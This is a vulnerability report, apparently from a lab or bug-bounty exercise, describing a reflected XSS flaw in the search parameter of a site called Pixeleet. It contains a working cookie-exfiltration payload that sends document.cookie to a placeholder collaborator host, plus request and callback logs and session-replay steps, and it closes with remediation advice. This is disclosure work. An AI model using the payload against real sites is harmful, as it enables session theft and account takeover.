## Title
Reflected XSS Leading to Account Takeover - Pixeleet (`pixeleet.pwnedbox.site`)

## Description
**Affected URL:** https://pixeleet.pwnedbox.site/

**Affected Parameter / Field:** `search` (GET query parameter on `/index.php`)  

**Vulnerability Type:** Reflected Cross-Site Scripting (Reflected XSS) -> Account Takeover

A **Reflected Cross-Site Scripting (XSS)** vulnerability exists in the `search` GET parameter on **Pixeleet** (`https://pixeleet.pwnedbox.site/index.php?search=...`). User-supplied search queries are reflected directly inside the search results page without proper HTML entity encoding or sanitization.

Because the `PHPSESSID` session cookie lacks the `HttpOnly` flag and no Content Security Policy is enforced, an attacker can craft a malicious search link containing JavaScript (`new Image().src=...` or `fetch(...)`) that exfiltrates a logged-in victim's `PHPSESSID` cookie to an attacker-controlled server (such as Burp Collaborator) when clicked—enabling **full account takeover**.

## Steps to Reproduce
1. Log in to a victim account on `https://pixeleet.pwnedbox.site/`.
2. Craft a malicious search URL containing a JavaScript cookie-exfiltration payload targeting an external listener (e.g., Burp Collaborator):
   ```text
   https://pixeleet.pwnedbox.site/index.php?search=%22%3E%3Cscript%3Enew%20Image().src%3D%27https%3A%2F%2FYOUR_COLLABORATOR_URL%2F%3Fc%3D%27%2Bdocument.cookie%3C%2Fscript%3E
   ```
3. Open the crafted URL in the victim's authenticated browser session and observe an incoming HTTP request on the collaborator/listener containing the victim's non-`HttpOnly` `PHPSESSID` cookie.
4. In a separate unauthenticated browser session on `https://pixeleet.pwnedbox.site/`, replace the `PHPSESSID` cookie value with the captured session token and refresh the page to confirm full account takeover.

## POC (Proof of Concept)
### Decoded Payload Used
```html
"><script>new Image().src='https://YOUR_COLLABORATOR_URL/?c='+document.cookie</script>
```

### HTTP Request (Victim Visiting Malicious Link)
```http
GET /index.php?search=%22%3E%3Cscript%3Enew%20Image().src%3D%27https%3A%2F%2FYOUR_COLLABORATOR_URL%2F%3Fc%3D%27%2Bdocument.cookie%3C%2Fscript%3E HTTP/2
Host: pixeleet.pwnedbox.site
User-Agent: Mozilla/5.0
Accept: text/html,application/xhtml+xml
```

### Out-of-Band Callback Received (Cookie Exfiltration)
```http
GET /?c=PHPSESSID=7679899cb00198a1fc820eedd9a9bb5d HTTP/1.1
Host: 
Referer: https://pixeleet.pwnedbox.site/
```

## Impact
An attacker can craft a malicious link using the trusted `https://pixeleet[.]pwnedbox.site/` domain and trick any logged-in user into clicking it to achieve **full account takeover**. Successful exploitation allows an attacker to:
* Steal active victim session cookies (`PHPSESSID`) and impersonate the user without needing their password.
* Access private profile details, modify account settings, or upload malicious content on behalf of the victim.
* Pivot to administrative takeover if an administrator clicks the crafted link.

## Remediation
* **Context-Aware Output Encoding:** Encode all user-supplied input from the `search` parameter using HTML entity encoding (`<` to `&lt;`, `>` to `&gt;`, `"` to `&quot;`, `'` to `&#x27;`) before rendering it in the search results heading.
* **Set `HttpOnly` and `Secure` Cookie Flags:** Configure the `PHPSESSID` session cookie with `HttpOnly`, `Secure`, and `SameSite=Strict` (or `Lax`) attributes so sensitive session tokens cannot be accessed via `document.cookie`.
* **Implement Content Security Policy (CSP):** Configure a strict `Content-Security-Policy` HTTP response header (e.g., `default-src 'self'; script-src 'self'`) to prevent inline script execution and block unauthorized outbound connections.
